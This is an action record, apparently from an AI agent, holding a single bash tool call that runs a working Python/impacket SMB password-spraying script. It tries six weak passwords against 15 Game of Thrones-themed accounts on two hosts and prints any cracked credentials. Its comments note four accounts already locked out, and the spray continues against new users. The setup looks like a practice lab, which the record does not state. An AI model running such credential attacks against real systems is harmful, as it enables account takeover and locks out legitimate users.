# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~60s, 对 .22/.23 跑 15 个未喷过 GoT 主题用户 × 6 弱口令矩阵, 立即产出 PWNED 或 Lockout 标签","directly_call_identifier":"smb_spray_unsprayed_got_users","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"\nimport os, sys, socket\nos.environ['OPENSSL_CONF'] = '/dev/null'\nfrom impacket.smbconnection import SMBConnection\n\n# 15 个未喷过的 GoT 主题用户(避开 4 个已锁的 vagrant/jon.snow/arya.stark/daenerys.targaryen)\nNEW_USERS = ['robb.stark', 'sansa.stark', 'cersei.lannister', 'jamie.lannister', 'stannis.baratheon', 'joffrey.baratheon', 'viserys.targaryen', 'dany.targaryen', 'tywin.lannister', 'varys', 'petyr.baelish', 'euron.greyjoy', 'theon.greyjoy', 'bran.stark', 'rickon.stark']\nPWDS = ['Password123', 'Welcome1', 'Passw0rd', 'Winter2019', 'Targaryen2019', 'vagrant']\nHOSTS = ['192.168.56.22', '192.168.56.23']\n\npwned = []\nlocked = []\nfail = []\nfor h in HOSTS:\n    for u in NEW_USERS:\n        for p in PWDS:\n            try:\n                s = SMBConnection(h, h, sess_port=445, timeout=4)\n                s.login(u, p)\n                pwned.append((h, u, p))\n                print(f'  PWNED: {u}@{h} with pwd={p}')\n                s.close()\n            except Exception as e:\n                err = str(e)\n                if 'STATUS_LOGON_FAILURE' in err:\n                    fail.append((h, u, p))\n                elif 'STATUS_ACCOUNT_LOCKED_OUT' in err:\n                    locked.append((h, u, p))\n                    print(f'  LOCKED: {u}@{h} (lockout - skip)')\n                else:\n                    print(f'  ERR: {u}@{h} pwd={p}: {err[:60]}')\n\nprint(f'\\\\n=== SUMMARY ===')\nprint(f'PWNED: {len(pwned)} | LOCKED: {len(locked)} | FAIL: {len(fail)}')\nfor h, u, p in pwned:\n    print(f'  PWNED: {u}@{h} : {p}')\n\"","timeout":90}}
```

